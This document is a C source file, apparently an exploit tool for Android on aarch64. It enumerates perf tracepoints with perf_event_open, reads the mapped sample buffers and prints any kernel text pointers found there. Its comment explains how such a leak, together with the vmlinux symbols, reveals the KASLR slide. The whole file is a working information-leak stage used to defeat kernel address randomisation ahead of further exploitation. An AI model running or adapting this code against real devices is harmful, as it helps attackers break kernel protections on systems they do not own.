/* Brute-force tracepoint ids via perf_event_open and scan the raw sample
 * payloads for kernel text pointers. Any leaked image pointer plus the
 * vmlinux symbol table gives the KASLR slide (slide is 2MB aligned, so a
 * pointer's low 21 bits identify candidate symbols exactly).
 * Read-only; no kernel state is touched.
 * Build: aarch64-linux-android35-clang -O2 -o perf_trace perf_trace.c */
#define _GNU_SOURCE
#include <linux/perf_event.h>
#include <sys/syscall.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <unistd.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <errno.h>

#define MAX_IDS 4096
static int ids[MAX_IDS];

static int open_tp(int id, int period)
{
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_TRACEPOINT;
    attr.size = sizeof(attr);
    attr.config = (uint64_t)id;
    attr.sample_period = (uint64_t)period;
    attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_RAW;
    attr.disabled = 0;
    return (int)syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
}

int main(int argc, char **argv)
{
    int n = 0;
    for (int id = 1; id < MAX_IDS && n < MAX_IDS; id++) {
        int fd = open_tp(id, 1);
        if (fd >= 0) {
            ids[n++] = id;
            close(fd);
        }
    }
    printf("open tracepoints: %d\n", n);
    for (int i = 0; i < n && i < 40; i++)
        printf("id=%d ", ids[i]);
    printf("\n");

    /* small ids first: a few potentially-leaky tracepoints are reserved their
     * low ids early in the enumeration order */
    for (int i = 0; i < n - 1; i++)
        for (int j = i + 1; j < n; j++) {
            if (ids[j] < ids[i]) {
                int t = ids[i];
                ids[i] = ids[j];
                ids[j] = t;
            }
        }
    int iters = argc > 1 ? atoi(argv[1]) : 200000;
    printf("loop iterations: %d\n", iters);

    long pg = sysconf(_SC_PAGESIZE);
    volatile unsigned long x = 0;
    for (int i = 0; i < n; i++) {
        int fd = open_tp(ids[i], 1);
        if (fd < 0)
            continue;
        void *buf = mmap(NULL, pg * 9, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (buf == MAP_FAILED) { close(fd); continue; }
        for (int k = 0; k < iters; k++)
            x += (unsigned long)syscall(__NR_getpid);
        struct perf_event_mmap_page *meta = buf;
        char *data = (char *)buf + pg;
        uint64_t head = meta->data_head, tail = 0;
        while (tail < head) {
            struct perf_event_header *h = (void *)(data + (tail % ((uint64_t)pg * 8)));
            if (h->size == 0 || h->size > 1024 || tail + h->size > head)
                break;
            if (h->type == PERF_RECORD_SAMPLE) {
                /* layout: header | ip (8) | raw_size (4) | raw */
                char *p = (char *)h + sizeof(*h);
                uint64_t ip = *(uint64_t *)p;
                uint32_t rawsz = *(uint32_t *)(p + 8);
                char *raw = p + 12;
                for (uint32_t o = 0; o + 8 <= rawsz; o += 8) {
                    uint64_t v = *(uint64_t *)(raw + o);
                    if (v >= 0xffffff8000000000ULL && v < 0xffffffc000000000ULL)
                        printf("LEAK id=%d ip=%016llx raw+%u=%016llx\n", ids[i],
                               (unsigned long long)ip, o, (unsigned long long)v);
                }
                if (ip >= 0xffffff8000000000ULL && ip < 0xffffffc000000000ULL)
                    printf("LEAK id=%d ip=%016llx rawsz=%u\n", ids[i],
                           (unsigned long long)ip, rawsz);
                for (uint32_t o = 0; o + 8 <= rawsz && o < 512; o += 8)
                    printf("RAW id=%d +%u %016llx\n", ids[i], o,
                           (unsigned long long)*(uint64_t *)(raw + o));
            }
            tail += h->size;
        }
        munmap(buf, pg * 9);
        close(fd);
    }
    (void)x;
    printf("done\n");
    return 0;
}
